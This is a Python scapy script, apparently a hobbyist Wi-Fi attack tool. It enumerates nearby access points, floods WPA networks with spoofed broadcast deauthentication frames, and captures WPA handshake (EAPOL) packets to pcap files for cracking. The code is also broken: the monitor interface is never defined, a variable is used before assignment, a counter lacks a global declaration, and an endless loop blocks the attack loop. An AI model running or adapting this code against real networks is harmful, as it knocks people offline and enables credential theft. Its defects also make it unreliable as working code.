import sys
import time
from threading import Thread
from scapy.all import *
import os
import json

eapol_count = 0
WPA = []
WEP = []
OAP = []
networks = {"WPA": WPA, "WEP": WEP, "Open": OAP}

#MON_IFACE = sys.argv[1]

def write_to_file():
    with open("networks.json", "w") as f:
        json.dump(networks, f)

def APEnumeration(pkt: Packet) -> None:
    if pkt.haslayer(Dot11Beacon):     # --> Beacon frame
        ssid = pkt[Dot11Elt].info.decode()   # --> Elements in management frame
        bssid = pkt[Dot11].addr2 # --> MAC address of the AP (addr1 is destination mac, addr2 is source mac, addr3 is the bssid or AP mac)
        stats = pkt[Dot11Beacon].network_stats() # --> stats has ssid, channel and crypto
        channel = stats.get("channel")
        crypto = stats.get("crypto")


        if "WPA/PSK" in crypto or "WPA2/PSK" in crypto:
            data = {"SSID": ssid, "BSSID": bssid, "Channel": channel, "Encryption": crypto}
            networks["WPA"].append(data)
            print(f"Found WPA AP: {ssid} ({bssid})")
        elif "WEP" in crypto:
            networks["WEP"].append(data)
            print(f"Found WEP AP: {ssid} ({bssid})")
        else:
            networks["Open"].append(data)
            print(f"Found Open AP: {ssid} ({bssid})")

        print(f"SSID: {ssid}, BSSID: {bssid}, Channel: {channel}, Encryption: {crypto}")



def deauth_attack(bssid: str, channel: int) -> None:
    os.system(f"sudo iwconfig {MON_IFACE} channel {channel}")
    packet = RadioTap()/Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)/Dot11Deauth() # ! spoofing source from bssid, and destination to all connected devices
    '''
    type = 0 is management frame
    subtype = 12 is deauthentication frame
    '''
    
    
    time.sleep(1)

    sendp(packet, iface=MON_IFACE, count=1000, inter=0.2, verbose=0)


'''
def capture_handshake(bssid: str, channel: int) -> None:
    os.system(f"sudo iwconfig {MON_IFACE} channel {channel}")
    def packet_handler(pkt: Packet) -> None:
        if pkt.haslayer(Dot11) and pkt.type == 2:  # Data frame
            if pkt.addr1 == bssid or pkt.addr2 == bssid:
                if pkt.haslayer(RadioTap) and pkt.haslayer(Dot11WEP):
                    print(f"Captured handshake for {bssid}")
                    wrpcap(f"{bssid}_handshake.pcap", pkt, append=True)
    
    sniff(iface=MON_IFACE, prn=packet_handler, timeout=60)  # Sniff for 60 seconds
'''
'''
def WPAhandshake(pkt: Packet) -> bool:
    if pkt.haslayer(EAPOL) and pkt.type == 0:  # EAPOL frame
        if pkt.addr1 == bssid or pkt.addr2 == bssid:
            return True
    return False

'''
def WPAhandshake(pkt: Packet) -> bool:
    pktdump = PcapWriter(f"tmp/{pkt.addr2}.pcap", append=True, sync=True)
    pktdump.write(pkt)
    

    if (EAPOL in pkt) or (pkt.haslayer(EAPOL) and pkt.type == 0):  # EAPOL frame
        eapol_count+=1

    if eapol_count >= 10:
        captured = True
        print(f"Captured handshake for {pkt.addr2}")
        return captured

def capture_handshake(bssid: str, channel: int) -> None:
    sniff(stop_filter=WPAhandshake, iface=MON_IFACE, timeout=60)





if __name__ == "__main__":
    # sniff(prn=APEnumeration, iface="wlan0", timeout=60)   # prn <function> runs fn on each packet
    
    # ! Configure your monitor interface
    write_to_file()
    saved_networks = []
    while True:
        with open("networks.json", "r") as f:
            saved_networks = json.load(f)["WPA"]

    for network in saved_networks:
        bssid = network["BSSID"]
        channel = network["Channel"]
        print(f"Starting deauth attack on {bssid} on channel {channel}")
        deauther = Thread(target=deauth_attack, args=(bssid, channel))
        deauther.daemon = True
        deauther.start()